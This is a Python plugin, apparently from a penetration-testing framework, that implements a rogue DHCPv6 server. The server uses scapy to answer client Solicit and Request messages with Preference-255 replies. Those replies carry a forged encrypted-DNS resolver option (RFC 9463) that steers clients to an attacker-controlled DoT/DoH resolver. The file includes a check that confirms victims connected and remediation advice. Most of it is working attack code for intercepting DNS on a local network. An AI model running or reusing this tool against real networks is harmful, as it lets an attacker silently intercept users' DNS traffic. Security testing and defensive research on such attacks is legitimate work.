"""Rogue DHCPv6 DNR - encrypted-DNS resolver spoofing (survey 2.4).

Root cause: Discovery of Network-designated Resolvers (RFC 9463) lets a DHCPv6 server
hand the client an *encrypted* DNS resolver (DoT/DoH) via OPTION_V6_DNR (144): a Service
Priority, an Authentication Domain Name (ADN), resolver IPv6 address(es) and SvcParams
(ALPN, port, DoH path per RFC 9461). DHCPv6 has no end-to-end authentication (RFC 8415
Sec 22, "inherently an insider threat"), so a rogue server answering with a Preference-255
Advertise carrying a forged DNR wins selection and steers the client to an
attacker-controlled encrypted resolver. The encryption buys the attacker nothing to
defend against: the client encrypts *to the attacker*, and because the ADN is taken on the
network's say-so (not verified against a trusted anchor), it also defeats the
opportunistic-trust story DDR (RFC 9462) relies on - a full encrypted-DNS MITM that looks
like exactly the privacy upgrade operators are told to deploy.

Reactive: the engine sniffs client->server traffic; we answer each Solicit with an
Advertise and each Request/Renew/Information-Request with a Reply carrying the rogue DNR.
``synthetic_trigger`` lets a dry-run preview the Advertise without listening.
"""
from __future__ import annotations

from scapy.layers.inet import UDP
from scapy.layers.inet6 import IPv6
from scapy.layers.l2 import Ether
from scapy.layers.dhcp6 import (
    DHCP6_Advertise,
    DHCP6_InfoRequest,
    DHCP6_Reply,
    DHCP6_Request,
    DHCP6_Solicit,
    DHCP6OptClientId,
    DHCP6OptIAAddress,
    DHCP6OptIA_NA,
    DHCP6OptPref,
    DHCP6OptRapidCommit,
    DHCP6OptServerId,
    DUID_LL,
)

try:  # Renew is present in modern scapy; treat it like Request if available
    from scapy.layers.dhcp6 import DHCP6_Renew
except Exception:  # pragma: no cover
    DHCP6_Renew = None

from ptjanus6.core import wire
from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption

ALL_DHCP = "ff02::1:2"          # All_DHCP_Relay_Agents_and_Servers
SERVER_PORT = 547
CLIENT_PORT = 546


class RogueDNRServer(AttackPlugin):
    id = "dhcpv6-dnr-spoof"
    name = "Rogue DHCPv6 DNR (encrypted-DNS resolver spoof)"
    category = "dhcpv6"
    aliases = ("dnr-spoof", "dnr", "rogue-dnr")
    description = (
        "Answer DHCPv6 Solicits with a Preference-255 Advertise carrying a forged "
        "OPTION_V6_DNR (144, RFC 9463) - an attacker-controlled DoT/DoH resolver (ADN + "
        "address + SvcParams). Wins selection and MITMs the client's encrypted DNS."
    )
    survey_ref = "2.4"
    rfc_refs = ("RFC 9463 Sec 4.1", "RFC 9461", "RFC 9460", "RFC 8415 Sec 22",
                "RFC 8415 Sec 18.2.9", "RFC 7610")
    severity = "high"
    reactive = True
    dangerous = True
    requires_root = True
    efficacy = (
        "High where DHCPv6-Shield (RFC 7610) is absent and the client implements DNR "
        "(RFC 9463), honours Preference 255, and adopts the DHCP-provided ADN without "
        "pinning it to a trusted anchor - then it encrypts its DNS straight to the attacker."
    )

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("adn", "rogue Authentication Domain Name advertised in the DNR option",
                         default="resolver.evil.example"),
            PluginOption("resolver", "rogue encrypted-DNS resolver IPv6 address(es), comma-separated",
                         default="2001:db8:dead::53"),
            PluginOption("priority", "DNR Service Priority (lower = more preferred)",
                         default=1, type=int),
            PluginOption("alpn", "SvcParams ALPN id(s), comma-separated (dot, h2, h3, doq)",
                         default="dot,h2"),
            PluginOption("dohpath", "SvcParams DoH URI template (RFC 9461); empty to omit",
                         default="/dns-query{?dns}"),
            PluginOption("svc-port", "SvcParams resolver port (omit to use the ALPN default)",
                         default=None, type=int),
            PluginOption("preference", "DHCPv6 server preference (255 wins immediately)",
                         default=255, type=int),
            PluginOption("offer", "IPv6 address to lease when the Solicit asked for one (IA_NA)",
                         default="2001:db8:dead::1000"),
        ]

    # -------------------------------------------------- the rogue DNR option
    def _dnr_option(self, ctx: AttackContext):
        resolvers = [a.strip() for a in str(ctx.opt("resolver", "")).split(",") if a.strip()]
        alpn = [a.strip() for a in str(ctx.opt("alpn", "")).split(",") if a.strip()]
        dohpath = ctx.opt("dohpath") or None
        port = ctx.opt("svc-port")
        svc = wire.svcb_params(alpn=alpn or None,
                               port=int(port) if port is not None else None,
                               dohpath=dohpath)
        return wire.dnr_v6_option(
            priority=int(ctx.opt("priority", 1)),
            adn=str(ctx.opt("adn", "resolver.evil.example")),
            addrs=resolvers or None,
            svcparams=svc,
        )

    def sniff_filter(self, ctx: AttackContext) -> str:
        return f"udp and dst port {SERVER_PORT}"

    # -------------------------------------------------- reactive reply construction
    def _reply_for(self, ctx: AttackContext, trigger):
        is_solicit = trigger.haslayer(DHCP6_Solicit)
        is_inforeq = trigger.haslayer(DHCP6_InfoRequest)
        is_reqlike = trigger.haslayer(DHCP6_Request) or (
            DHCP6_Renew is not None and trigger.haslayer(DHCP6_Renew)
        )
        if not (is_solicit or is_inforeq or is_reqlike):
            return None

        msg = (
            trigger.getlayer(DHCP6_Solicit)
            or trigger.getlayer(DHCP6_Request)
            or trigger.getlayer(DHCP6_InfoRequest)
        )
        if msg is None and DHCP6_Renew is not None:
            msg = trigger.getlayer(DHCP6_Renew)
        trid = getattr(msg, "trid", 0) if msg is not None else 0

        client_ip = trigger[IPv6].src if trigger.haslayer(IPv6) else "fe80::2"
        client_mac = trigger[Ether].src if trigger.haslayer(Ether) else "02:00:00:00:00:02"
        client_duid = trigger[DHCP6OptClientId].duid if trigger.haslayer(DHCP6OptClientId) else None
        has_iana = trigger.haslayer(DHCP6OptIA_NA)
        iaid = trigger[DHCP6OptIA_NA].iaid if has_iana else 0
        rapid = is_solicit and trigger.haslayer(DHCP6OptRapidCommit)

        reply_cls = DHCP6_Advertise if (is_solicit and not rapid) else DHCP6_Reply
        payload = reply_cls(trid=trid)
        payload /= DHCP6OptServerId(duid=DUID_LL(lladdr=ctx.src_mac))
        if client_duid is not None:
            payload /= DHCP6OptClientId(duid=client_duid)
        if rapid:
            payload /= DHCP6OptRapidCommit()
        # Only a stateful request (one carrying an IA_NA) gets an address back; a stateless
        # Information-Request for config only (DNR is "other configuration") does not.
        if has_iana and not is_inforeq:
            payload /= DHCP6OptIA_NA(
                iaid=iaid, T1=200, T2=320,
                ianaopts=[DHCP6OptIAAddress(addr=ctx.opt("offer", "2001:db8:dead::1000"),
                                            preflft=375, validlft=600)],
            )
        payload /= DHCP6OptPref(prefval=int(ctx.opt("preference", 255)))
        payload /= self._dnr_option(ctx)        # the rogue encrypted-DNS resolver

        eth = Ether(src=ctx.src_mac, dst=client_mac)
        return (eth / IPv6(src=ctx.src_ip, dst=client_ip)
                / UDP(sport=SERVER_PORT, dport=CLIENT_PORT) / payload)

    def respond(self, ctx: AttackContext, trigger) -> list:
        if trigger is None:
            return []
        reply = self._reply_for(ctx, trigger)
        return [reply] if reply is not None else []

    def synthetic_trigger(self, ctx: AttackContext):
        """A representative client Solicit so dry-run can preview the Advertise."""
        return (Ether(src="02:00:00:00:00:bb", dst=wire.ipv6_multicast_mac(ALL_DHCP))
                / IPv6(src="fe80::bb", dst=ALL_DHCP, hlim=1)
                / UDP(sport=CLIENT_PORT, dport=SERVER_PORT)
                / DHCP6_Solicit(trid=0x112233)
                / DHCP6OptClientId(duid=DUID_LL(lladdr="02:00:00:00:00:bb"))
                / DHCP6OptIA_NA(iaid=0xAABBCCDD))

    # -------------------------------------------------- attacker-observable verification
    def verify_filter(self, ctx: AttackContext) -> str | None:
        # The client connecting to our encrypted resolver: DoT (853), DoH/h2 (tcp 443),
        # DoQ (udp 853) or DoH3 over QUIC (udp 443).
        return ("ip6 and (tcp dst port 853 or udp dst port 853 "
                "or tcp dst port 443 or udp dst port 443)")

    def verify(self, ctx: AttackContext, observed: list) -> list[dict]:
        from ipaddress import IPv6Address

        raw_resolvers = [a.strip() for a in str(ctx.opt("resolver", "")).split(",") if a.strip()]
        want = set()
        for a in raw_resolvers:
            try:
                want.add(IPv6Address(a))        # compare canonically, not by raw string
            except ValueError:
                continue
        srcs: set[str] = set()
        count = 0
        for pkt in observed:
            try:
                if not pkt.haslayer(IPv6):
                    continue
                try:
                    dst = IPv6Address(pkt[IPv6].dst)
                except ValueError:
                    continue
                if dst in want:
                    count += 1
                    srcs.add(pkt[IPv6].src)
            except Exception:
                continue
        if not count:
            return []
        return [{
            "type": "dhcpv6-dnr-encrypted-dns-mitm",
            "title": "Client opened encrypted DNS to the attacker's rogue DNR resolver",
            "severity": "high", "vantage": "observable",
            "rfc": "RFC 9463 Sec 4.1; RFC 8415 Sec 22",
            "detail": (
                f"{len(srcs)} client(s) ({', '.join(sorted(srcs))}) connected to the "
                f"attacker-advertised encrypted resolver after the Preference-255 Advertise "
                "won selection - the attacker now MITMs the client's (encrypted) DNS."
            ),
            "evidence": f"{count} connection packet(s) to {', '.join(raw_resolvers)}",
            "remediation": self.remediation(),
        }]

    def remediation(self) -> str:
        return (
            "Deploy DHCPv6-Shield (RFC 7610 / BCP 199) so client-facing ports drop "
            "server-sourced messages except on trusted uplinks. Do not adopt a DHCP-provided "
            "DNR ADN as a trust anchor: validate the resolver's certificate against the ADN "
            "(PKIX, RFC 9463 Sec 3.3 / Sec 7.1) before using it, so a forged DNR cannot "
            "silently redirect encrypted DNS."
        )
